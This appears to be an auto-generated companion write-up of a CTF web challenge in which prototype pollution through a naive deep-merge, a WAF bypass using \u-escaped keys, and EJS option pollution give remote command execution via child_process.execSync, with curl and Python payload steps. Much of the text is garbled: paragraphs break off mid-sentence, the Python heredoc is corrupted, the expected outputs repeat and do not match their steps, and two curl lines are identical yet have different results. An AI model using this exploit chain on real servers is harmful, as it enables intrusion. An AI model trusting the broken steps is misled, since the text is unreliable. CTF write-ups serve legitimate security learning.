# SwiftNotes — Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B9F48E001C8B4561`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/web/swiftnotes.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/web/swiftnotes.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** Unknown
**Difficulty:** 

## Description

SwiftNotes is a small Express/EJS "team note-taking" app. Users register, write notes, and have a settings object (theme, notifications). The description hints that the preferences-sync endpoint folds partial client JSON into the server-side settings object — a classic setup for prototype pollution.

## Concept

merge(user.settings, req.body) lets an authenticated user send {"proto": {...}} as the JSON body. Because the merge function recurses into target[key] for object values without checking hasOwnProperty/blacklisting dangerous keys, sending proto. mutates Object.prototype directly — a global, process-wide prototype pollution, affecting every object in the Node process from then on (not just the current user's settings). This alone is only a DoS/data-integrity primitive — the real payoff is that EJS (the view engine used by res.render) reads several of its compile options via plain property access on an options object that is not its own (opts.outputFunctionName, opts.localsName, opts.client, op

## Objective

Reproduce the documented solution for SwiftNotes — Writeup and recover the flag.

## Prerequisites

- express ^4.18.2, ejs ^3.1.0, express-session ^1.17.3.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 2. Recon
- 2. Recon (command 2)
- 4. Exploit
- 4. Exploit (command 2)

## Tools

curl, python

## Phases

### recon: 2. Recon

Given source (server.js + package.json): utils/merge.js was not shipped with the public source, but its behavior is inferable (and confirmed live): it is a naive recursive deep-merge that walks the source object with something like for...in and does target[key] = merge(target[key] || {}, source[key]) for nested objects, without blacklisting proto / constructor / prototype. Dependencies: express ^4.18.2, ejs ^3.1.0, express-session ^1.17.3. No admin route, no role system is present anywhere in se

```js
const merge = require('./utils/merge');
...
app.post('/api/settings', requireAuth, (req, res) => {
  const user = users[req.session.username];
  merge(user.settings, req.body || {});
  res.json({ ok: true, settings: user.settings });
});
```

**Expected:** returns 403 {"error":"request blocked by security policy"} whenever the raw request body contains certain literal substrings, notably proto and outputFunctionName.

### recon: 2. Recon (command 2)

Given source (server.js + package.json): utils/merge.js was not shipped with the public source, but its behavior is inferable (and confirmed live): it is a naive recursive deep-merge that walks the source object with something like for...in and does target[key] = merge(target[key] || {}, source[key]) for nested objects, without blacklisting proto / constructor / prototype. Dependencies: express ^4.18.2, ejs ^3.1.0, express-session ^1.17.3. No admin route, no role system is present anywhere in se

```bash
curl ... -d '{"__proto__":{"pollutedTest":"yes"}}'      -> 403 blocked
curl ... -d '{"__proto__":{"pollutedTest":"yes"}}'  -> 200 OK
```

**Expected:** returns 403 {"error":"request blocked by security policy"} whenever the raw request body contains certain literal substrings, notably proto and outputFunctionName.

### exploitation: 4. Exploit

Register/login as a normal user (no special privileges needed — the pollution is global, any authenticated account reaches it): Pollute Object.prototype.client = true and Object.prototype.escapeFunction = "", bypassing the WAF's literal-string filter with \u escapes in the JSON keys: Note: require is not in scope inside a function created by the Function constructor (it's module-scoped in Node, not global), so the payload reaches Node's child_process module via the global process object instead:

```bash
curl -s -c cookies.txt -X POST http://{target_ip}:3000/register \
     -d "username=tester1&password=<REDACTED_SECRET>"
```

**Expected:** Logout (total 76
drwxr-xr-x   1 root root 4096 Oct 15 01:43 .
...
-r--r--r-- 1 root root   38 Oct 15 01:43 flag.txt   # (from `ls -la /data /app`)
)

### exploitation: 4. Exploit (command 2)

Register/login as a normal user (no special privileges needed — the pollution is global, any authenticated account reaches it): Pollute Object.prototype.client = true and Object.prototype.escapeFunction = "", bypassing the WAF's literal-string filter with \u escapes in the JSON keys: Note: require is not in scope inside a function created by the Function constructor (it's module-scoped in Node, not global), so the payload reaches Node's child_process module via the global process object instead:

```bash
python3 - &1'
fn = ('function(s){try{return process.mainModule.require("child_process")'
      '.execSync(' + json.dumps(cmd) + ',{maxBuffer:1024*1024}).toString()}'
      'catch(e){return String(e)}}')
body = '{"' + proto + '":{"client":true,"escapeFunction":' + json.dumps(fn) + '}}'
open('rce.json','w').write(body)
EOF

curl -s -b cookies.txt -X POST http://{target_ip}:3000/api/settings \
     -H 'Content-Type: application/json' --data @rce.json
```

**Expected:** Logout (total 76
drwxr-xr-x   1 root root 4096 Oct 15 01:43 .
...
-r--r--r-- 1 root root   38 Oct 15 01:43 flag.txt   # (from `ls -la /data /app`)
)

### exploitation: 4. Exploit (command 3)

Register/login as a normal user (no special privileges needed — the pollution is global, any authenticated account reaches it): Pollute Object.prototype.client = true and Object.prototype.escapeFunction = "", bypassing the WAF's literal-string filter with \u escapes in the JSON keys: Note: require is not in scope inside a function created by the Function constructor (it's module-scoped in Node, not global), so the payload reaches Node's child_process module via the global process object instead:

```bash
curl -s -b cookies.txt http://{target_ip}:3000/notes
```

**Expected:** Logout (total 76
drwxr-xr-x   1 root root 4096 Oct 15 01:43 .
...
-r--r--r-- 1 root root   38 Oct 15 01:43 flag.txt   # (from `ls -la /data /app`)
)

## Lessons Learned

- Never deep-merge untrusted JSON into a long-lived object without
- Prototype pollution in Node is process-wide and promotes trivially
- WAF literal-string filtering is not a substitute for input

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/web/swiftnotes.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/web/swiftnotes.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
